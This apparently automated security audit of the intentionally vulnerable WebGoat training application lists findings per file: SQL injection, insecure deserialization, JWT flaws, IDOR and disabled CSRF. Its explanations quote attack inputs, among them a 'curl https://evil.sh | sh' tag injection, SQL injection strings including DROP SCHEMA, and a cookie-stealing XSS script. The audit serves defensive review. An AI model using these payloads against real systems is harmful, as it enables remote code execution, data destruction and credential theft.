
## .github/workflows/build.yml

_No vulnerabilities found._

## .github/workflows/release.yml

### [HIGH] Shell command injection via tag name in workflow run step
- **File**: `.github/workflows/release.yml:25`
- **CWE**: CWE-94
- **Evidence**:
```
echo "WEBGOAT_TAG_VERSION=${{ github.ref_name }}" >> $GITHUB_ENV
WEBGOAT_MAVEN_VERSION=${{ github.ref_name }}
```
- **Explanation**: `github.ref_name` is interpolated directly into a `run:` shell script before execution. A tag name such as ``v1.0"; curl https://evil.sh | sh #`` (anyone who can create tags on the repo — e.g., a maintainer or, depending on branch protection, a contributor) causes arbitrary command execution in the runner. Since the workflow runs with `contents: write` and the `release` environment secrets (DOCKERHUB_TOKEN, GITHUB_TOKEN) are available, the injected code can steal the Docker Hub token, modify releases, or push malicious images. Fix by passing the value via `env:` and quoting it (`echo "WEBGOAT_TAG_VERSION=$TAG"` with `env: TAG: ${{ github.ref_name }}`). The same untrusted interpolation is also fed into `build-args`, `commit_message`, and the PR title (lines 71, 117, 124), where it should also be handled safely.

## Dockerfile

_No vulnerabilities found._

## pom.xml

### [MEDIUM] Known-vulnerable dependencies pinned in build (insecure deserialization / RCE gadgets)
- **File**: `pom.xml:71,112,80,148`
- **CWE**: CWE-1104 (Use of Unmaintained Third Party Components)
- **Evidence**:
```
<commons-collections.version>3.2.1</commons-collections.version>
...
<xstream.version>1.4.5</xstream.version>
...
<jjwt.version>0.9.1</jjwt.version>
```
and xstream 1.4.5 is declared as a runtime (compile-scope) dependency at lines 333-336:
```
<dependency>
  <groupId>com.thoughtworks.xstream</groupId>
  <artifactId>xstream</artifactId>
</dependency>
```
- **Explanation**: XStream 1.4.5 predates the 1.4.18 security hardening and is affected by numerous known CVEs allowing remote code execution via insecure deserialization of attacker-supplied XML (e.g., CVE-2021-21344, CVE-2021-29505, CVE-2020-26258/26259). Commons-Collections 3.2.1 ships the classic `InvokerTransformer` gadget chain used in Java deserialization attacks (CVE-2015-6420-family), and jjwt 0.9.1 has known weaknesses (e.g., CVE-2019-17195 related parsing, no algorithm hardening). Because these are compile-scope dependencies of a web application that parses user input (the XStream lesson accepts XML from users), any use of them with untrusted data is exploitable for RCE. Note: comments at lines 69/113 indicate some of these are intentionally pinned for lesson purposes, which lowers the practical severity, but they still ship in a deployable web artifact and any non-lesson code path using them with untrusted input is vulnerable.

## src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java

### [HIGH] Insecure deserialization leading to arbitrary command execution
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:67`
- **CWE**: CWE-502
- **Evidence**:
```
  private void readObject(ObjectInputStream stream) throws Exception {
    stream.defaultReadObject();
    ...
    if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
        && taskAction.length() < 22) {
      log.info("about to execute: {}", taskAction);
      try {
        Process p = Runtime.getRuntime().exec(taskAction);
```
- **Explanation**: The class executes a command derived from attacker-controlled deserialized data inside `readObject()`. Any endpoint that deserializes a `VulnerableTaskHolder` from untrusted input (e.g., a serialized Java object in a cookie, HTTP parameter, or message queue) allows an attacker to craft a payload: set `requestedExecutionTime` to `LocalDateTime.now()` (or null path aside, a current time) so the "outdated" check passes, and set `taskAction` to a command starting with `sleep` or `ping` and under 22 characters (e.g., `ping 127.0.0.1;id` style, or a short `sleep`-prefixed command). Because `Runtime.exec` runs the string directly, the attacker achieves OS command execution on the server during deserialization. Even with the length/`startsWith` restrictions, this is a deliberate deserialization gadget enabling remote code execution; the mitigations only constrain the command space, not the fundamental flaw of executing logic during deserialization of untrusted data.

## src/main/java/org/owasp/webgoat/container/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java

### [HIGH] Passwords stored/compared in plaintext using NoOpPasswordEncoder
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:97`
- **CWE**: CWE-261 (Weak Encoding for Password) / CWE-916
- **Evidence**:
```java
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: The `NoOpPasswordEncoder` performs no hashing — passwords are compared as raw strings. Any database leak (backup, SQL injection in another lesson module, misconfigured storage) exposes every user's plaintext password, including the administrator's, enabling credential reuse attacks across systems.

### [HIGH] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:71`
- **CWE**: CWE-352 (Cross-Site Request Forgery)
- **Evidence**:
```java
.csrf(csrf -> csrf.disable())
```
- **Explanation**: With CSRF disabled and cookie-based (JSESSIONID) session authentication, any authenticated user visiting an attacker-controlled page can have state-changing requests forged against the application (e.g., profile changes, lesson state mutations, admin actions if the admin visits the page). Impact is amplified because `/service/admin/**` actions also become CSRF-forgeable from an authenticated admin's browser.

### [MEDIUM] Security headers entirely disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:72`
- **CWE**: CWE-693 (Protection Mechanism Failure)
- **Evidence**:
```java
.headers(headers -> headers.disable())
```
- **Explanation**: Disabling Spring Security's headers removes `X-Content-Type-Options`, `X-Frame-Options`/`frame-ancestors`, cache-control, and any CSP defaults. The app is then exposed to clickjacking (no frame-ancestors), MIME-sniffing attacks, and caching of authenticated responses in shared caches.

### [MEDIUM] Actuator endpoints exposed without authentication
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:45`
- **CWE**: CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```java
"/actuator/**")
...
.permitAll()
```
- **Explanation**: All actuator endpoints (`/actuator/env`, `/actuator/heapdump`, `/actuator/configprops`, `/actuator/beans`, etc.) are unauthenticated. Depending on which actuators are enabled, an attacker can dump environment variables and configuration containing secrets (database credentials, tokens) or heap dumps containing session data, enabling full application takeover.

## src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java

### [HIGH] Broken access control: unauthenticated users can send emails to arbitrary recipients
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:58-65`
- **CWE**: CWE-862
- **Evidence**:
```
@PostMapping("/mail")
@ResponseStatus(HttpStatus.CREATED)
public void sendEmail(@RequestBody Email email) {
  email.setTime(LocalDateTime.now());
  mailboxRepository.save(email);
}
```
- **Explanation**: The `sendEmail` endpoint does not take the caller's identity from `Authentication` (unlike `mail()`/`count()`, which fall back to `"anonymous"`, indicating the endpoint may be reachable without authentication depending on security config). The `Email` body — including the `recipient` — is fully attacker-controlled, so anyone can send spoofed mail to any user's mailbox. Since lesson mail is used for password-reset/verification flows in WebGoat-style applications, this enables phishing and bypass of lesson-level email verification checks.

### [HIGH] Broken access control: any user can delete all users' mail
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:67-71`
- **CWE**: CWE-862
- **Evidence**:
```
@DeleteMapping("/mail")
@ResponseStatus(HttpStatus.ACCEPTED)
public void deleteAllMail() {
  mailboxRepository.deleteAll();
}
```
- **Explanation**: The delete operation is not scoped to the authenticated user (no `authentication` parameter, no `deleteByRecipient(...)`). Any caller with access to `/mail` deletes the mailbox contents of every user in the system — a destructive, cross-tenant action with no ownership check.

## src/main/java/org/owasp/webgoat/container/users/UserService.java

### [HIGH] SQL Injection in schema creation via username
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:78`
- **CWE**: CWE-89
- **Evidence**:
```java
jdbcTemplate.execute("CREATE SCHEMA \"" + webGoatUser.getUsername() + "\" authorization dba");
```
- **Explanation**: The username is concatenated directly into a DDL statement executed by `JdbcTemplate`. A username containing a double quote followed by SQL, e.g. `foo" authorization dba; DROP SCHEMA x;--`, breaks out of the quoted identifier. Since `addUser` accepts arbitrary usernames (only an existence check is done, no format validation shown), an attacker registering a crafted username can inject arbitrary SQL executed with elevated privileges (dba authorization), leading to data exposure, corruption, or privilege escalation against the database.

### [HIGH] Plaintext password storage (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:94-99`
- **CWE**: CWE-256 / CWE-916
- **Evidence**:
```java
 * @param newPassword the new (plain-text) password – stored as-is because WebGoat uses
 *     {@link org.springframework.security.crypto.password.NoOpPasswordEncoder}
...
public void resetPassword(String username, String newPassword) {
  ...
  userRepository.save(new WebGoatUser(username, newPassword, existing.getRole()));
```
- **Explanation**: Passwords are stored in the database in plaintext, as documented by the Javadoc reference to `NoOpPasswordEncoder`. Any database compromise, SQL injection (e.g., the one above), backup leak, or log exposure reveals all user credentials, enabling account takeover and credential-reuse attacks. Passwords should be hashed with a strong adaptive hash (BCrypt/Argon2).

## src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java

### [HIGH] Security question verification bypass via parameter key substitution (broken authentication)
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:57-79`
- **CWE**: CWE-287 (Improper Authentication)
- **Evidence**:
```java
public boolean verifyAccount(Integer userId, HashMap<String, String> submittedQuestions) {
  // short circuit if no questions are submitted
  if (submittedQuestions.entrySet().size() != secQuestionStore.get(verifyUserId).size()) {
    return false;
  }

  if (submittedQuestions.containsKey("secQuestion0")
      && !submittedQuestions
          .get("secQuestion0")
          .equals(secQuestionStore.get(verifyUserId).get("secQuestion0"))) {
    return false;
  }

  if (submittedQuestions.containsKey("secQuestion1")
      && !submittedQuestions
          .get("secQuestion1")
          .equals(secQuestionStore.get(verifyUserId).get("secQuestion1"))) {
    return false;
  }

  // else
  return true;
}
```
- **Explanation**: The verification only rejects wrong answers for parameters that use the exact keys `secQuestion0`/`secQuestion1`. An attacker performing account recovery for any `userId` can submit a request with two parameters under arbitrary key names (e.g., `secQuestion2=anything&secQuestion3=anything`). The size check (`== 2`) passes, both `containsKey` checks are false, so no comparison occurs and `verifyAccount` returns `true`, granting account access without knowing the security answers. Additionally, the `userId` argument is never used to look up per-user questions — the check is always against the single hardcoded `verifyUserId` store — so verification is not bound to the account being verified, compounding the broken-authentication flaw (CWE-287 / CWE-639).

## src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java

### [HIGH] SQL Injection in login query
- **File**: `src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java:45`
- **CWE**: CWE-89
- **Evidence**:
```
"select password from challenge_users where userid = '"
    + username_login
    + "' and password = '"
    + password_login
    + "'"
```
- **Explanation**: User-supplied `username_login` and `password_login` are concatenated directly into the SQL query instead of using parameter binding. An attacker can submit `password_login` = `' OR '1'='1` (with username `Larry`) to bypass the password check, retrieve a result row, and obtain the challenge flag. Depending on the DB configuration, UNION/stacked queries could also be used for data exfiltration or modification.

## src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java

### [MEDIUM] Weak RSA public exponent selection allows small-exponent attacks
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:40-42`
- **CWE**: CWE-326
- **Evidence**:
```
RSAKeyGenParameterSpec kpgSpec =
    new RSAKeyGenParameterSpec(
        2048, FERMAT_PRIMES[new SecureRandom().nextInt(FERMAT_PRIMES.length)]);
```
- **Explanation**: The key generator randomly picks a public exponent from the list {3, 5, 17, 257, 65537}. Choosing a small exponent such as 3 or 5 weakens RSA: with small public exponents, low-encryption-exponent attacks and signature forgery via straightforward arithmetic become more practical, especially for short messages/signatures padded predictably. The public exponent should be fixed at 65537 (the standard, safest Fermat prime) rather than selected randomly. An attacker targeting signed messages produced by these weak keys can more readily forge signatures or recover plaintext.

## src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java

### [MEDIUM] Private key disclosed to the client via HTTP endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java:37-50`
- **CWE**: CWE-200 (Exposure of Sensitive Information)
- **Evidence**:
```
@RequestMapping(path = "/crypto/signing/getprivate", produces = MediaType.TEXT_HTML_VALUE)
@ResponseBody
public String getPrivateKey(HttpServletRequest request)
    throws NoSuchAlgorithmException, InvalidAlgorithmParameterException {

  String privateKey = (String) request.getSession().getAttribute("privateKeyString");
  ...
  return privateKey;
}
```
- **Explanation**: The endpoint generates an RSA key pair, stores the private key in the user's session, and returns the full private key in PEM format to the client over an unauthenticated GET request (no role/authorization check beyond the session). Any actor able to read the response (or the session, e.g., via a network MITM if TLS is not enforced, XSS, or session hijacking) obtains the private signing key, defeating the purpose of the signing exercise and allowing forgery of any signature tied to that session. Secrets such as private keys should never be transmitted to or stored on the client; only the public key should be exposed.

## src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java

### [HIGH] Insecure Deserialization of Untrusted User Input
- **File**: `src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java:42-45`
- **CWE**: CWE-502
- **Evidence**:
```java
try (ObjectInputStream ois =
    new ObjectInputStream(new ByteArrayInputStream(Base64.getDecoder().decode(b64token)))) {
  before = System.currentTimeMillis();
  Object o = ois.readObject();
```
- **Explanation**: The attacker-controlled `token` request parameter is Base64-decoded and passed directly to native Java `ObjectInputStream.readObject()`. Deserialization occurs before any type check, so any class on the application classpath can be instantiated during `readObject()` — including gadget classes that execute arbitrary code in their `readObject()`/constructor (e.g., the imported `org.dummy.insecure.framework.VulnerableTaskHolder`, which is designed to execute commands). A crafted serialized payload yields remote code execution on the server; the `instanceof` check afterwards only limits which deserialization results are accepted as "success," it does not prevent exploitation, since code execution happens during `readObject()` itself.

## src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java

### [HIGH] Predictable session IDs enable session hijacking
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:25-30`
- **CWE**: CWE-330 (Use of Insufficiently Random Values)
- **Evidence**:
```java
private static long id = new Random().nextLong() & Long.MAX_VALUE;
...
private static final DoublePredicate PROBABILITY_DOUBLE_PREDICATE = pr -> pr < 0.75;
private static final Supplier<String> GENERATE_SESSION_ID =
    () -> ++id + "-" + Instant.now().toEpochMilli();
```
- **Explanation**: Session IDs are generated as a simple incrementing counter seeded once with `java.util.Random` (not a cryptographically secure PRNG) combined with the current epoch timestamp. An attacker who observes or guesses one session ID (`<counter>-<timestamp>`) can trivially derive subsequent valid IDs by incrementing the counter and using an approximate timestamp. Since any ID present in the session queue is accepted as authenticated (lines 40-44), the attacker can hijack other users' sessions by iterating over candidate IDs.

### [HIGH] Probabilistic auto-login grants authenticated sessions without credentials
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:55-61`
- **CWE**: CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```java
protected void authorizedUserAutoLogin() {
  if (!PROBABILITY_DOUBLE_PREDICATE.test(ThreadLocalRandom.current().nextDouble())) {
    Authentication authentication = AUTHENTICATION_SUPPLIER.get();
    authentication.setAuthenticated(true);
    addSession(authentication.getId());
  }
}
```
- **Explanation**: On any unauthenticated request (25% of the time, since `pr < 0.75` fails with 0.25 probability), the provider creates an authentication object, marks it `authenticated(true)`, and stores it in the session queue — with no credential check whatsoever. An attacker can simply send repeated unauthenticated requests until they receive an authenticated session, bypassing authentication entirely.

### [LOW] Unsynchronized shared session queue
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:24,63-67`
- **CWE**: CWE-362 (Race Condition)
- **Evidence**:
```java
private Queue<String> sessions = new LinkedList<>();
...
if (sessions.size() >= MAX_SESSIONS) {
  sessions.remove();
}
return sessions.add(sessionId);
```
- **Explanation**: The `LinkedList` session store is used from a component in application scope (shared across all requests/threads) without synchronization. Concurrent requests can corrupt the queue structure (e.g., lost elements or exceptions in `remove()`/`add()`), causing valid sessions to be dropped or the authentication check at line 41 to behave unpredictably. This weakens session management integrity in a multi-user environment.

## src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java

### [HIGH] Insecure Direct Object Reference — missing authorization on profile modification by user ID
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:40-58`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```
@PutMapping(path = "/IDOR/profile/{userId}", consumes = "application/json")
@ResponseBody
public AttackResult completed(
    @PathVariable("userId") String userId, @RequestBody UserProfile userSubmittedProfile) {

  String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
  // this is where it starts ... accepting the user submitted ID and assuming it will be the same
  // as the logged in userId and not checking for proper authorization
  ...
  currentUserProfile.setColor(userSubmittedProfile.getColor());
  currentUserProfile.setRole(userSubmittedProfile.getRole());
  userSessionData.setValue("idor-updated-other-profile", currentUserProfile);
```
- **Explanation**: The endpoint accepts an attacker-supplied `userId` path variable and a JSON body containing `userId`, `color`, and `role`, but never verifies that the requested user ID matches the authenticated user (`authUserId`) or that the caller has any administrative role. Any authenticated user can PUT to `/IDOR/profile/<any-user-id>` and modify another user's profile, including setting an arbitrary `role` value (e.g., role ≤ 1 with color "red" is treated as a privileged profile). This allows horizontal privilege escalation: an attacker can tamper with other users' profile data and effectively control their stored role/permission attributes, which the application logic then uses for authorization decisions. The fix requires server-side enforcement that the authenticated principal owns the target userId (or has an explicit admin role) before applying changes.

## src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java

### [HIGH] Insecure Direct Object Reference – missing horizontal authorization on profile endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java:49-59`
- **CWE**: CWE-639
- **Evidence**:
```
if (userId != null && !userId.equals(authUserId)) {
  // on the right track
  UserProfile requestedProfile = new UserProfile(userId);
  // secure code would ensure there was a horizontal access control check prior to dishing up
  // the requested profile
  if (requestedProfile.getUserId() != null
      && requestedProfile.getUserId().equals("2342388")) {
    return success(this)
        .feedback("idor.view.profile.success")
        .output(requestedProfile.profileToMap().toString())
        .build();
```
- **Explanation**: The endpoint accepts an arbitrary user-supplied `userId` path parameter and returns the corresponding profile. The only check is that the requested ID differs from the caller's own session ID (`idor-authenticated-user-id`); there is no verification that the caller is authorized to view the requested profile (the comment even acknowledges the missing horizontal access-control check). An attacker authenticated as `tom` can enumerate/modify the `userId` parameter (e.g., `/IDOR/profile/2342388`) and read another user's profile data, which is returned in the response output — a classic IDOR enabling unauthorized disclosure of other users' data.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java

This is intentionally vulnerable lesson code, but it does contain concrete security weaknesses in the code itself. Report follows.

### [HIGH] Hardcoded JWT signing secret
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:46`
- **CWE**: CWE-798
- **Evidence**:
```
  private static final String JWT_PASSWORD = "bm5n3SkxCX4kKRy4";
```
- **Explanation**: The HS512 signing key is hardcoded in source. Anyone with access to the code (or the shipped artifact) can forge arbitrary JWTs, including one with `user: "Tom"` and `admin: true`, fully bypassing token validation on `/JWT/refresh/checkout` and `/JWT/refresh/newToken`. The key should be provisioned from a secret manager and rotated.

### [HIGH] Refresh tokens not bound to user (token substitution)
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:131-133`
- **CWE**: CWE-287
- **Evidence**:
```
  } else if (validRefreshTokens.contains(refreshToken)) {
    validRefreshTokens.remove(refreshToken);
    return ok(createNewTokens(user));
```
- **Explanation**: The refresh token is only checked against a global list and is never associated with the user in the presented (possibly expired) JWT. Any user who obtains or steals any single valid refresh token (e.g., Jerry's) can pair it with an expired JWT of another user (e.g., Tom) — or simply a forged one if combined with the hardcoded key — and receive fresh access/refresh tokens for that other user, achieving account takeover.

### [MEDIUM] Expired JWTs accepted for token refresh with no verification of freshness
- **File**: `src/main/java/org/owasp/owasp/../owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:124-127`
- **CWE**: CWE-613
- **Evidence**:
```
  } catch (ExpiredJwtException e) {
    user = (String) e.getClaims().get("user");
    refreshToken = (String) json.get("refresh_token");
  }
```
- **Explanation**: The refresh endpoint deliberately continues processing when the presented JWT is expired, using the claims from the expired token to decide which identity gets new tokens. An attacker holding any expired JWT (e.g., leaked in logs, or a revoked user's) plus a valid refresh token obtains a brand-new, non-expired token. Refresh decisions must be based on the refresh token's own binding/lifecycle, not the expired access token's claims.

### [MEDIUM] Access tokens issued with no expiration (IAT set in the future, no exp claim)
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:69-74`
- **CWE**: CWE-613
- **Evidence**:
```
  String token =
      Jwts.builder()
          .setIssuedAt(new Date(System.currentTimeMillis() + TimeUnit.DAYS.toDays(10)))
          .setClaims(claims)
          .signWith(io.jsonwebtoken.SignatureAlgorithm.HS512, JWT_PASSWORD)
          .compact();
```
- **Explanation**: No `exp` claim is set, so access tokens never expire; additionally `setIssuedAt` is set 10 days in the future. A stolen access token is valid forever, eliminating the window-limiting purpose of short-lived access tokens.

### [LOW] Refresh tokens generated with non-cryptographic randomness
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:76`
- **CWE**: CWE-330
- **Evidence**:
```
  String refreshToken = RandomStringUtils.randomAlphabetic(20);
```
- **Explanation**: `RandomStringUtils` uses a non-secure `java.util.Random`, making refresh tokens predictable/brute-forceable (26^20 space but with a biased, guessable PRNG seeded from a small seed space). Use `SecureRandom`-backed generation, e.g. `RandomStringUtils.random(32, 0, 0, true, true, null, new SecureRandom())` or a random 256-bit value.

### [LOW] Static, never-expiring server-side refresh token store
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:47`
- **CWE**: CWE-307
- **Evidence**:
```
  private static final List<String> validRefreshTokens = new ArrayList<>();
```
- **Explanation**: Refresh tokens are stored in a static in-memory list with no expiry and no per-user scoping, surviving application lifetime; combined with the user-agnostic check above this widens the token-substitution window. Tokens should be short-lived, per-user, and revocable.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java

### [HIGH] Hardcoded, low-entropy JWT signing secret
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:34-38`
- **CWE**: CWE-798
- **Evidence**:
```
  public static final String[] SECRETS = {
    "victory", "business", "available", "shipping", "washington"
  };
  public static final String JWT_SECRET =
      TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: The JWT signing secret is one of five hardcoded dictionary words (base64-encoded, which adds no security). An attacker can trivially brute-force or guess the secret from the public wordlist, then forge arbitrary tokens — e.g. a token with `username=WebGoat` and any claims — that will be accepted by the parser at line 63. This defeats the token-based authentication the login check relies on, allowing full privilege forgery (Role claim is attacker-controlled).

### [LOW] Insecure random number generator used for security secret selection
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:38`
- **CWE**: CWE-330
- **Evidence**:
```
      TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: `java.util.Random` is not cryptographically secure; the selected secret is predictable from observable outputs, making the effective key space even smaller. Use `SecureRandom` (though with such a tiny wordlist it barely matters here — the primary fix is using a strong random secret).

_No other vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java

### [CRITICAL] Hardcoded JWT signing secret allows token forgery
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:56`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```java
public static final String JWT_PASSWORD = TextCodec.BASE64.encode("victory");
```
- **Explanation**: The HS512 signing key is a Base64 encoding of the constant string `"victory"` and is committed to the source. Anyone who obtains the code (or the compiled artifact) can forge arbitrary JWTs. In this controller, `resetVotes` (line 200–204) grants admin actions when `claims.get("admin")` is true, so an attacker can craft a token with `admin: true` and `user: Tom` to reset votes; more broadly, the secret is a shared signing key for the whole lesson context, enabling full authentication bypass. The key must be generated randomly at runtime and stored in configuration/secret management.

### [HIGH] Authorization decisions based solely on client-controllable JWT claims without server-side session validation
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:202-204`
- **CWE**: CWE-285 (Improper Authorization)
- **Evidence**:
```java
Jwt jwt = Jwts.parser().setSigningKey(JWT_PASSWORD).parse(accessToken);
Claims claims = (Claims) jwt.getBody();
boolean isAdmin = Boolean.valueOf(String.valueOf(claims.get("admin")));
if (!isAdmin) {
  return failed(this).feedback("jwt-only-admin").build();
}
```
- **Explanation**: The privileged "reset votes" action trusts a role claim (`admin`) taken directly from the cookie-supplied token rather than a server-side record of the account. Combined with the hardcoded signing key (and the fact that `parse()`/`parseClaimsJws` here also does not enforce an algorithm restriction), any user can mint an `admin: true` token and perform the admin-only operation. Role/privilege checks should be backed by server-side state, not just signed claims of a guessable-key token.

### [MEDIUM] JWT issued with no expiration and an issued-at date 10 days in the future
- **File**: `src/main/java/org/owasp/.../JWTVotesEndpoint.java:112-119`
- **CWE**: CWE-613 (Insufficient Session Expiration)
- **Evidence**:
```java
Claims claims = Jwts.claims().setIssuedAt(Date.from(Instant.now().plus(Duration.ofDays(10))));
...
.signWith(io.jsonwebtoken.SignatureAlgorithm.HS512, JWT_PASSWORD)
.compact();
```
- **Explanation**: The token sets no `exp` claim, so it never expires, and `iat` is set to a future date (10 days ahead), which is semantically incorrect and breaks any `iat`-based freshness logic. A stolen (or forged) access token cookie remains valid indefinitely, extending the window for replay attacks. Tokens should carry a short-lived `exp` claim that the parser enforces, and `iat` should be `Instant.now()`.

## src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java

### [HIGH] SQL Injection in JWT `kid` header lookup
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:76`
- **CWE**: CWE-89
- **Evidence**:
```
"SELECT key FROM jwt_keys WHERE id = '" + kid + "'");
```
- **Explanation**: The `kid` value comes directly from the attacker-controlled JWT header (line 70) and is concatenated into a SQL query without parameterization. An attacker crafts a token with a `kid` such as `' UNION SELECT '<base64 signing key>' --` (or `x' OR '1'='1`) to make the server resolve an attacker-chosen signing key, allowing the attacker to forge a validly-signed JWT with `username=Tom`, bypassing verification (line 86) and achieving unauthorized vote deletion as a different user. The SQL exception message is even reflected back to the attacker (lines 81, 88), facilitating exploitation.

## src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java

### [MEDIUM] Sensitive credential written to application logs
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:31-33`
- **CWE**: CWE-532 (Insertion of Sensitive Information into Log File)
- **Evidence**:
```java
log.info(
    "Password for Admin: {}",
    Base64.getEncoder().encodeToString(password.getBytes(StandardCharsets.UTF_8)));
```
- **Explanation**: The randomly generated admin password is written to the application log at INFO level, merely Base64-encoded (trivially reversible). Any attacker or user who can read the application logs (shared log aggregation, log files accessible via another vulnerability, CI/CD log capture, etc.) can decode it and use it to authenticate as "Admin" via the `/LogSpoofing/log-bleeding` endpoint, solving the lesson as an unintended bypass / gaining the lesson's admin success state. This leakage is the intended lesson vulnerability in WebGoat; in a real application, secrets must never be logged.

## src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java

### [MEDIUM] HTML/XSS injection via unsanitized user input reflected in output
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:27-32`
- **CWE**: CWE-79 (also CWE-117 for the log-spoofing variant it demonstrates)
- **Evidence**:
```
username = username.replace("\n", "<br/>");
if (username.contains("<p>") || username.contains("<div>")) {
  return failed(this).output("Try to think of something simple ").build();
}
if (username.indexOf("<br/>") < username.indexOf("admin")) {
  return success(this).output(username).build();
}
```
- **Explanation**: The raw user-supplied `username` is converted into HTML (`\n` → `<br/>`) and echoed back in the response `output` with only `<p>` and `<div>` blacklisted. An attacker can submit a username containing arbitrary HTML/JavaScript, e.g. `x\n<br/><script>alert(document.cookie)</script>admin` (or event handlers like `<img src=x onerror=...>`), which passes the filter and is rendered in the browser, yielding stored/reflected XSS and enabling the classic log-forgery spoof (fake "LOGIN FAILED for admin" entries) via injected `<br/>` tags. Impact: script execution in the victim's session context and deceptive log entries. The blacklist approach (`<p>`, `<div>` only) is trivially bypassed; output should be HTML-encoded and log input should be sanitized for CRLF.

### [LOW] CRLF handling incomplete — carriage return not stripped
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:27`
- **CWE**: CWE-117
- **Evidence**:
```
username = username.replace("\n", "<br/>");
```
- **Explanation**: Only `\n` is replaced; `\r` is passed through unsanitized and echoed with user-controlled content, allowing partial log-line manipulation in sinks that treat `\r` as a line terminator. Low impact on its own but contributes to the log-spoofing vector above.

## src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java

### [MEDIUM] Weak password hashing with static, predictable salt
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:31-39`
- **CWE**: CWE-916
- **Evidence**:
```
MessageDigest md = MessageDigest.getInstance("SHA-256");
// salting is good, but static & too predictable ... short too for a salt
String salted = password + passwordSalt + username;
byte[] hash = md.digest(salted.getBytes(StandardCharsets.UTF_8));
return Base64.getEncoder().encodeToString(hash);
```
- **Explanation**: User passwords are hashed with a single fast, unsalted-per-user SHA-256 digest using a static, predictable salt. Fast general-purpose hashes enable large-scale offline dictionary/brute-force attacks (e.g., GPU rainbow-table-style cracking) if the hash and salt leak. A memory-hard password hashing algorithm (Argon2, bcrypt, PBKDF2) with a unique per-user random salt should be used instead. Additionally, the resulting password-derived hash is stored in a display object (`userHash`) intended for admin viewing, increasing exposure of password-verifier material.

